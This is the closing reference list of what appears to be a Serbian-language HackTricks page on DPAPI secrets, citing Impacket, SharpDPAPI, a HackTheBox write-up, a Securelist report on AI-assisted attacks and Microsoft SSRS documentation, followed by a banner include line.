- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: злоупотреба AD ACL-ова, разбијање KeePassXC Argon2 хеша и DPAPI дешифровање за добијање администраторских права на DC-у](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – употреба и опције](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI на делу: употреба вештачке интелигенције у стварним нападима на организације](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn – Чување шифрованих података сервера за извештаје](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn – конфигурациона датотека RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
